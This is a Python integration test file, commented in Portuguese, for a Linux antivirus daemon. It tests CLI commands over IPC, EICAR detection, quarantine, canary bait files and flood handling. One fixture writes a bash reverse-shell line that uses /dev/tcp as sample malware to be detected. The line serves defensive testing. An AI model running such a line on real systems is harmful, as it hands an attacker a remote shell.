"""
tests/test_cli_ipc.py
======================
Testes de integração end-to-end: sobe o daemon real (subprocess, socket
Unix de verdade) e valida contra ele os comandos CLI migrados pro padrão
"IPC primeiro, cai pro SQLite direto se o daemon não estiver rodando"
(Patch 11 — ver docs/architecture.md).

Gap que este arquivo fecha (registrado em EK-Protection.md, rodadas
2026-08-23/08-24): a suite unitária cobre cada módulo isolado com mocks,
mas nunca sobe um daemon real nem invoca a CLI como processo — os bugs
de "exige sudo" corrigidos no Patch 11 só tinham validação manual, sem
teste automatizado que pegasse uma regressão futura.

Cada teste roda em ambiente isolado (EKP_DATA_DIR por tmp_path do
pytest), nunca toca configuração ou dados reais do sistema.
"""

from __future__ import annotations

import os
import subprocess
import sys
import time
from pathlib import Path
from typing import Iterator

import pytest

# Arquivo EICAR padrão da indústria (inofensivo, feito pra ser detectado)
# e o SHA-256 real correspondente, já corrigido na assinatura demo do
# scanner (ver ekprotection/scanner/signatures.py).
EICAR_CONTENT = (
    r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
)
EICAR_SHA256 = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"

_BIN_DIR = Path(sys.executable).parent


def _run_cli(*args: str, env: dict) -> subprocess.CompletedProcess:
    return subprocess.run(
        [str(_BIN_DIR / "ekp"), *args],
        env=env,
        capture_output=True,
        text=True,
        timeout=15,
    )


def _wait_for(condition, message: str, timeout: float = 15.0):
    """Espera ``condition()`` devolver algo verdadeiro e devolve esse valor."""
    deadline = time.monotonic() + timeout
    while True:
        value = condition()
        if value:
            return value
        if time.monotonic() >= deadline:
            pytest.fail(f"{message} ({timeout:.0f}s)")
        time.sleep(0.2)


@pytest.fixture
def lab_env(tmp_path: Path) -> dict:
    """Ambiente isolado: EKP_DATA_DIR próprio + config.yaml próprio, nunca
    toca /var/lib, /var/log, /run ou /etc reais."""
    watch_dir = tmp_path / "watch"
    watch_dir.mkdir()
    config_path = tmp_path / "config.yaml"
    config_path.write_text(
        f"monitor:\n  paths:\n    - {watch_dir}\n"
        "signatures:\n  auto_update: false\n"
    )

    env = dict(os.environ)
    env["EKP_DATA_DIR"] = str(tmp_path)
    env["EKP_CONFIG_PATH_FOR_TEST"] = str(config_path)  # só uso interno do teste
    return env


@pytest.fixture
def running_daemon(lab_env: dict) -> Iterator[dict]:
    """Sobe `ekp start` (foreground) como subprocesso real, aguarda o
    socket IPC responder, e garante encerramento limpo no teardown."""
    config_path = lab_env["EKP_CONFIG_PATH_FOR_TEST"]
    proc = subprocess.Popen(
        [str(_BIN_DIR / "ekp"), "start", "--config", config_path],
        env=lab_env,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True,
    )

    socket_path = f"{lab_env['EKP_DATA_DIR']}/run/daemon.sock"
    from ekprotection.daemon import IPCClient
    client = IPCClient(socket_path)

    deadline = time.monotonic() + 10
    alive = False
    while time.monotonic() < deadline:
        if proc.poll() is not None:
            out = proc.stdout.read() if proc.stdout else ""
            pytest.fail(f"Daemon morreu ao subir (ambiente isolado):\n{out}")
        if client.is_alive():
            alive = True
            break
        time.sleep(0.2)

    if not alive:
        proc.terminate()
        proc.wait(timeout=5)
        pytest.fail("Daemon não respondeu via IPC dentro do timeout (10s).")

    try:
        yield lab_env
    finally:
        if proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                proc.kill()
                proc.wait(timeout=5)


# ---------------------------------------------------------------------------
# ekp logs tail — via daemon (IPC) e fallback direto ao SQLite
# ---------------------------------------------------------------------------

class TestLogsTail:
    def test_tail_via_daemon_ipc(self, running_daemon: dict) -> None:
        config_path = running_daemon["EKP_CONFIG_PATH_FOR_TEST"]
        result = _run_cli("logs", "tail", "-n", "10", "--config", config_path, env=running_daemon)
        assert result.returncode == 0, result.stdout + result.stderr
        # O próprio start do engine grava um evento "system.start" nos logs
        # estruturados — se aparece aqui, o round-trip via IPC funcionou.
        assert "system.start" in result.stdout

    def test_tail_fallback_direct_sqlite_after_daemon_stopped(
        self, running_daemon: dict
    ) -> None:
        config_path = running_daemon["EKP_CONFIG_PATH_FOR_TEST"]
        # Confirma via IPC primeiro...
        result_ipc = _run_cli("logs", "tail", "-n", "10", "--config", config_path, env=running_daemon)
        assert result_ipc.returncode == 0

        # ...depois derruba o daemon e confirma que o mesmo comando ainda
        # funciona lendo o SQLite direto (fallback do padrão Patch 11).
        stop = _run_cli("stop", "--config", config_path, env=running_daemon)
        assert stop.returncode == 0, stop.stdout + stop.stderr
        time.sleep(0.5)

        result_direct = _run_cli("logs", "tail", "-n", "10", "--config", config_path, env=running_daemon)
        assert result_direct.returncode == 0, result_direct.stdout + result_direct.stderr
        assert "system.start" in result_direct.stdout


# ---------------------------------------------------------------------------
# ekp exceptions list — via daemon (IPC)
# ---------------------------------------------------------------------------

class TestExceptionsListViaIPC:
    def test_list_reflects_entry_added_directly(self, running_daemon: dict) -> None:
        config_path = running_daemon["EKP_CONFIG_PATH_FOR_TEST"]

        add = _run_cli(
            "exceptions", "add", "whitelist", "path", "/tmp/algum-caminho-confiavel",
            "--comment", "teste-integracao", "--config", config_path,
            env=running_daemon,
        )
        assert add.returncode == 0, add.stdout + add.stderr

        result = _run_cli(
            "exceptions", "list", "--json", "--config", config_path, env=running_daemon
        )
        assert result.returncode == 0, result.stdout + result.stderr

        import json
        entries = json.loads(result.stdout)
        assert any(e["value"] == "/tmp/algum-caminho-confiavel" for e in entries)


# ---------------------------------------------------------------------------
# ekp scan file — via daemon (IPC), detecção real do EICAR
# ---------------------------------------------------------------------------

class TestScanFileViaIPC:
    def test_scan_eicar_via_daemon_detects_threat(
        self, running_daemon: dict, tmp_path: Path
    ) -> None:
        config_path = running_daemon["EKP_CONFIG_PATH_FOR_TEST"]
        eicar_path = tmp_path / "eicar_test_file.com"
        eicar_path.write_text(EICAR_CONTENT)

        import hashlib
        assert hashlib.sha256(eicar_path.read_bytes()).hexdigest() == EICAR_SHA256

        result = _run_cli(
            "scan", "file", str(eicar_path), "--json", "--config", config_path,
            env=running_daemon,
        )
        # Exit code 1 é o comportamento esperado quando uma ameaça é
        # detectada (convenção estilo grep/clamscan) — não é um erro do CLI.
        assert result.returncode == 1, result.stdout + result.stderr

        import json
        data = json.loads(result.stdout)
        assert data["verdict"].lower() in ("threat", "ameaça", "ameaca")
        assert data["threat_name"] == "EICAR.Test.File"


# ---------------------------------------------------------------------------
# ekp scan full / paths — via daemon (IPC streaming, Patch 11)
# ---------------------------------------------------------------------------

class TestScanStreamingViaIPC:
    """Cobre o item que ficou pendente 3 rodadas seguidas (08-23/08-24/08-25)
    no roadmap Patch 11: scan_quick/scan_full/scan_paths via IPC exigem
    progresso streamado pelo socket, diferente do request/response de 1
    linha só usado pelos outros comandos — ver protocolo em daemon.py."""

    def test_scan_full_via_daemon_detects_eicar(
        self, running_daemon: dict, tmp_path: Path
    ) -> None:
        config_path = running_daemon["EKP_CONFIG_PATH_FOR_TEST"]
        # lab_env aponta monitor.paths pro mesmo watch_dir usado aqui —
        # `ekp scan full` sem args escaneia exatamente essa pasta.
        watch_dir = tmp_path / "watch"
        eicar_path = watch_dir / "eicar_test_file.com"
        eicar_path.write_text(EICAR_CONTENT)

        result = _run_cli(
            "scan", "full", "--json", "--config", config_path, env=running_daemon
        )
        assert result.returncode == 1, result.stdout + result.stderr

        import json
        data = json.loads(result.stdout)
        assert data["scan_type"] == "full"
        assert data["threats_found"] == 1
        assert data["errors"] == 0

    def test_scan_paths_via_daemon_streams_progress_and_falls_back(
        self, running_daemon: dict, tmp_path: Path
    ) -> None:
        config_path = running_daemon["EKP_CONFIG_PATH_FOR_TEST"]
        watch_dir = tmp_path / "watch"
        clean_path = watch_dir / "arquivo_limpo.txt"
        clean_path.write_text("nada de suspeito aqui")

        # Via IPC (daemon rodando)...
        result_ipc = _run_cli(
            "scan", "paths", str(watch_dir), "--json", "--config", config_path,
            env=running_daemon,
        )
        assert result_ipc.returncode == 0, result_ipc.stdout + result_ipc.stderr
        import json
        data_ipc = json.loads(result_ipc.stdout)
        assert data_ipc["scan_type"] == "paths"
        assert data_ipc["scanned_files"] == 1
        assert data_ipc["threats_found"] == 0

        # ...depois derruba o daemon e confirma o fallback pro scan local
        # direto (sem IPC) chega no mesmo resultado.
        stop = _run_cli("stop", "--config", config_path, env=running_daemon)
        assert stop.returncode == 0, stop.stdout + stop.stderr
        time.sleep(0.5)

        result_direct = _run_cli(
            "scan", "paths", str(watch_dir), "--json", "--config", config_path,
            env=running_daemon,
        )
        assert result_direct.returncode == 0, result_direct.stdout + result_direct.stderr
        data_direct = json.loads(result_direct.stdout)
        assert data_direct["scanned_files"] == 1
        assert data_direct["threats_found"] == 0


# ---------------------------------------------------------------------------
# ekp quarantine info / stats — via daemon (IPC), fecha o último gap real
# de sudo do Patch 11 (cmd_list já tinha sido migrado em 2026-08-22, info/
# stats continuavam abrindo o SQLite root-owned direto)
# ---------------------------------------------------------------------------

# Reverse shell literal inofensivo (nunca executado, só o padrão de texto
# que um invasor real usaria) — mesmo conteúdo do teste intenso de invasão
# simulada de 2026-08-29 (tests/test_engine.py), reaproveitado aqui só pra
# gerar um item real em quarentena via `ekp scan file` (que também dispara
# auto-quarentena, igual ao caminho do monitor).
_REVERSE_SHELL_CONTENT = b"#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"


class TestQuarantineInfoStatsViaIPC:
    def _quarantine_one_item(
        self, running_daemon: dict, tmp_path: Path
    ) -> dict:
        """Escaneia um reverse shell simulado via `ekp scan file` (daemon
        real) pra gerar um item de quarentena de verdade, e retorna o
        dict da entrada via `ekp quarantine list --json`."""
        config_path = running_daemon["EKP_CONFIG_PATH_FOR_TEST"]
        evil_path = tmp_path / "update.sh"
        evil_path.write_bytes(_REVERSE_SHELL_CONTENT)

        scan = _run_cli(
            "scan", "file", str(evil_path), "--json", "--config", config_path,
            env=running_daemon,
        )
        assert scan.returncode == 1, scan.stdout + scan.stderr  # ameaça detectada

        listing = _run_cli(
            "quarantine", "list", "--json", "--config", config_path,
            env=running_daemon,
        )
        assert listing.returncode == 0, listing.stdout + listing.stderr

        import json
        entries = json.loads(listing.stdout)
        assert len(entries) == 1, "esperava exatamente 1 item auto-quarentenado"
        return entries[0]

    def test_info_via_daemon_ipc(self, running_daemon: dict, tmp_path: Path) -> None:
        entry = self._quarantine_one_item(running_daemon, tmp_path)
        config_path = running_daemon["EKP_CONFIG_PATH_FOR_TEST"]

        result = _run_cli(
            "quarantine", "info", str(entry["id"]), "--json", "--config", config_path,
            env=running_daemon,
        )
        assert result.returncode == 0, result.stdout + result.stderr

        import json
        data = json.loads(result.stdout)
        assert data["quarantine_id"] == entry["quarantine_id"]
        assert data["sha256"] == entry["sha256"]

    def test_stats_via_daemon_ipc(self, running_daemon: dict, tmp_path: Path) -> None:
        self._quarantine_one_item(running_daemon, tmp_path)
        config_path = running_daemon["EKP_CONFIG_PATH_FOR_TEST"]

        result = _run_cli(
            "quarantine", "stats", "--json", "--config", config_path, env=running_daemon,
        )
        assert result.returncode == 0, result.stdout + result.stderr

        import json
        data = json.loads(result.stdout)
        assert data["active"] == 1
        assert data["total"] == 1

    def test_info_and_stats_fallback_direct_sqlite_after_daemon_stopped(
        self, running_daemon: dict, tmp_path: Path
    ) -> None:
        entry = self._quarantine_one_item(running_daemon, tmp_path)
        config_path = running_daemon["EKP_CONFIG_PATH_FOR_TEST"]

        stop = _run_cli("stop", "--config", config_path, env=running_daemon)
        assert stop.returncode == 0, stop.stdout + stop.stderr
        time.sleep(0.5)

        import json

        info = _run_cli(
            "quarantine", "info", str(entry["id"]), "--json", "--config", config_path,
            env=running_daemon,
        )
        assert info.returncode == 0, info.stdout + info.stderr
        assert json.loads(info.stdout)["quarantine_id"] == entry["quarantine_id"]

        stats = _run_cli(
            "quarantine", "stats", "--json", "--config", config_path, env=running_daemon,
        )
        assert stats.returncode == 0, stats.stdout + stats.stderr
        assert json.loads(stats.stdout)["active"] == 1


class TestDaemonReload:
    """SIGHUP matava o daemon (ação padrão do kernel) sem log; com
    Restart=on-failure o systemd não reiniciava. Isca nova só valia no
    próximo start (medido 2026-11-09)."""

    @staticmethod
    def _client(env: dict):
        from ekprotection.daemon import IPCClient
        return IPCClient(f"{env['EKP_DATA_DIR']}/run/daemon.sock")

    @staticmethod
    def _daemon_pid(env: dict) -> int:
        return int(Path(f"{env['EKP_DATA_DIR']}/run/daemon.pid").read_text().strip())

    @staticmethod
    def _canary_hits(client) -> int:
        return client.send("log_search", event="file.canary_accessed", limit=50)["data"]["total"]

    def test_sighup_keeps_daemon_alive_and_applies_new_canary(
        self, running_daemon: dict, tmp_path: Path
    ) -> None:
        import signal
        env = running_daemon
        cfg_path = Path(env["EKP_CONFIG_PATH_FOR_TEST"])
        bait = tmp_path / "home"; bait.mkdir()
        bait = bait / "wallet_backup.json"
        bait.write_text("FAKE\n"); os.chmod(bait, 0o600)
        cfg_path.write_text(cfg_path.read_text().replace(
            "monitor:\n", f"monitor:\n  canary_paths:\n    - {bait}\n", 1))
        os.chmod(cfg_path, 0o600)

        os.kill(self._daemon_pid(env), signal.SIGHUP)
        time.sleep(1.5)
        client = self._client(env)
        assert client.is_alive(), "daemon morreu com SIGHUP"
        assert client.send("status")["data"]["monitor"]["canary"]["canaries"] == [str(bait)]
        bait.read_text()
        time.sleep(1.5)
        assert self._canary_hits(client) == 1

    def test_cli_canary_add_reloads_running_daemon(
        self, running_daemon: dict, tmp_path: Path
    ) -> None:
        env = running_daemon
        cfg_path = env["EKP_CONFIG_PATH_FOR_TEST"]
        os.chmod(cfg_path, 0o600)
        d = tmp_path / "home"; d.mkdir()
        bait = d / "seed_backup.txt"
        r = _run_cli("canary", "add", str(bait), "--kind", "seed", "--config", cfg_path, env=env)
        assert r.returncode == 0, r.stdout + r.stderr
        assert "Daemon recarregado: iscas +1 -0" in r.stdout
        client = self._client(env)
        assert client.send("status")["data"]["monitor"]["canary"]["canaries"] == [str(bait)]
        bait.read_text()
        time.sleep(1.5)
        assert self._canary_hits(client) == 1

        r = _run_cli("canary", "remove", str(bait), "--config", cfg_path, env=env)
        assert r.returncode == 0 and "iscas +0 -1" in r.stdout, r.stdout

    def test_ipc_reload_refuses_tampered_config(self, running_daemon: dict) -> None:
        env = running_daemon
        os.chmod(env["EKP_CONFIG_PATH_FOR_TEST"], 0o666)
        data = self._client(env).send("reload")["data"]
        assert data["applied"] is False and data["reason"] == "rejected"
        assert self._client(env).is_alive()


class TestDaemonFifo:
    """`mkfifo x.png` + `mv` dentro de um monitor.path (/tmp é padrão, qualquer
    usuário grava) travava o event loop no `is_elf()` do auto-scan: IPC e
    iscas mudos, processo vivo pro systemd. Abrir o FIFO pra escrita gerava
    outro CLOSED e travava de novo (medido 2026-11-14)."""

    def test_fifo_in_watch_does_not_wedge_daemon(self, running_daemon: dict, tmp_path: Path) -> None:
        import signal
        env = running_daemon
        cfg_path = Path(env["EKP_CONFIG_PATH_FOR_TEST"])
        home = tmp_path / "home"; home.mkdir()
        bait = home / "wallet_backup.json"
        bait.write_text("FAKE\n"); os.chmod(bait, 0o600)
        cfg_path.write_text(cfg_path.read_text().replace(
            "monitor:\n", f"monitor:\n  canary_paths:\n    - {bait}\n", 1))
        os.chmod(cfg_path, 0o600)
        pid = int(Path(f"{env['EKP_DATA_DIR']}/run/daemon.pid").read_text().strip())
        os.kill(pid, signal.SIGHUP)
        time.sleep(1.5)

        from ekprotection.daemon import IPCClient
        client = IPCClient(f"{env['EKP_DATA_DIR']}/run/daemon.sock", timeout=3.0)
        watch = tmp_path / "watch"
        (watch / "sub").mkdir()
        os.mkfifo(watch / "sub" / "x.png")
        time.sleep(0.5)
        os.rename(watch / "sub" / "x.png", watch / "x.png")   # MOVED
        time.sleep(2)
        try:
            # escritor abre e fecha: CLOSED no FIFO
            os.close(os.open(watch / "x.png", os.O_WRONLY | os.O_NONBLOCK))
        except OSError:
            pass   # ENXIO = ninguém lendo, que é o esperado
        time.sleep(1.5)
        assert client.send("status")["data"]["monitor"], "daemon travou com FIFO no monitor.path"
        bait.read_text()
        time.sleep(1.5)
        assert client.send("log_search", event="file.canary_accessed", limit=50)["data"]["total"] == 1


class TestDaemonFloodCanary:
    """Flood de scripts num monitor.path (/tmp é padrão) atrasava o alerta da
    isca em 45-58s (4s de flood) e perdia dezenas de milhares de eventos sem
    contar (`dropped` = 0). Medido com daemon real em 2026-11-16.

    Limite do atraso (ERP #732): era 3 s fixo e falhava sem defeito com a
    máquina carregada (3,2 s na VPS com carga ~2, 01/12; até 2,3 s no lab
    com a cota de CPU saturada, 04/12). Agora cobra ``8 s + 4 × base``, sendo
    a base o atraso de uma isca sem flood medido antes (mesma máquina, mesmo
    momento: cresce se a máquina estiver muito lenta), no máximo
    ``_CANARY_MAX_S``. O teto fica bem abaixo do defeito (45-58 s), que
    continua reprovado em qualquer carga."""

    _CANARY_MIN_S = 8.0
    _CANARY_MAX_S = 15.0

    @classmethod
    def _canary_limit(cls, base: float) -> float:
        return min(cls._CANARY_MAX_S, cls._CANARY_MIN_S + 4.0 * max(0.0, base))

    def test_canary_limit_scales_with_base_and_is_capped(self) -> None:
        assert self._canary_limit(0.1) == pytest.approx(8.4)
        assert self._canary_limit(1.0) == pytest.approx(12.0)
        assert self._canary_limit(-1.0) == pytest.approx(8.0)
        assert self._canary_limit(60.0) == self._CANARY_MAX_S < 45.0

    def test_flood_does_not_delay_canary_and_drops_are_counted(
        self, running_daemon: dict, tmp_path: Path
    ) -> None:
        import signal, threading
        from datetime import datetime, timezone
        env = running_daemon
        cfg_path = Path(env["EKP_CONFIG_PATH_FOR_TEST"])
        home = tmp_path / "home"; home.mkdir()
        bait = home / "wallet_backup.json"
        # Isca só para a base: a mesma isca não alertaria de novo (cooldown 60 s).
        base_bait = home / "seed_backup.txt"
        for b in (bait, base_bait):
            b.write_text("FAKE\n"); os.chmod(b, 0o600)
        cfg_path.write_text(cfg_path.read_text().replace(
            "monitor:\n",
            f"monitor:\n  canary_paths:\n    - {bait}\n    - {base_bait}\n", 1))
        os.chmod(cfg_path, 0o600)
        pid = int(Path(f"{env['EKP_DATA_DIR']}/run/daemon.pid").read_text().strip())
        os.kill(pid, signal.SIGHUP)

        from ekprotection.daemon import IPCClient
        client = IPCClient(f"{env['EKP_DATA_DIR']}/run/daemon.sock", timeout=30.0)
        _wait_for(
            lambda: sorted(client.send("status")["data"]["monitor"]["canary"]["canaries"])
            == sorted([str(bait), str(base_bait)]), "daemon não aplicou as iscas novas")

        def canary_ts(path: Path) -> float | None:
            data = client.send("log_search", event="file.canary_accessed", limit=20)["data"]
            for e in data.get("entries") or data.get("results") or []:
                if os.path.realpath(e.get("file_path") or "") == os.path.realpath(path):
                    return datetime.fromisoformat(e["timestamp"]).replace(
                        tzinfo=timezone.utc).timestamp()
            return None

        base_bait.read_text(); base_opened = time.time()
        base = _wait_for(lambda: canary_ts(base_bait), "alerta da isca de base não foi registrado") - base_opened
        limit = self._canary_limit(base)
        watch = tmp_path / "watch"
        stop = time.monotonic() + 3.0

        def flood() -> None:
            i = 0
            while time.monotonic() < stop:
                (watch / f"s{i % 500}.sh").write_text("#!/bin/sh\necho oi\n")
                i += 1
        # Rajada com o daemon parado: os eventos se acumulam no inotify e chegam
        # de uma vez, enchendo a fila em qualquer máquina. Com ele rodando, numa
        # máquina rápida nada era descartado e `dropped > 0` falhava às vezes.
        os.kill(pid, signal.SIGSTOP)
        try:
            for i in range(3000):
                (watch / f"s{i % 500}.sh").write_text("#!/bin/sh\necho oi\n")
        finally:
            os.kill(pid, signal.SIGCONT)
        th = threading.Thread(target=flood); th.start()
        time.sleep(1.0)
        bait.read_text(); opened = time.time()
        th.join()

        # A espera é folgada; o atraso cobrado abaixo é o do registro no log.
        ts = _wait_for(lambda: canary_ts(bait), "alerta da isca não foi registrado", timeout=90.0)
        total = client.send("log_search", event="file.canary_accessed", limit=5)["data"]["total"]
        assert total == 2, f"esperava 1 alerta por isca, veio {total}"
        print(f"\nisca: atraso {ts - opened:.2f}s, base {base:.2f}s, limite {limit:.1f}s")
        assert ts - opened < limit, (
            f"alerta da isca atrasou {ts - opened:.1f}s atrás do flood "
            f"(limite {limit:.1f}s; base sem flood {base:.2f}s)")
        _wait_for(
            lambda: client.send("status")["data"]["monitor"]["counters"]["dropped"] > 0,
            "nenhum evento contado como descartado")
        _wait_for(
            lambda: client.send("log_search", event="monitor.overflow", limit=5)["data"]["total"],
            "overflow não foi registrado")
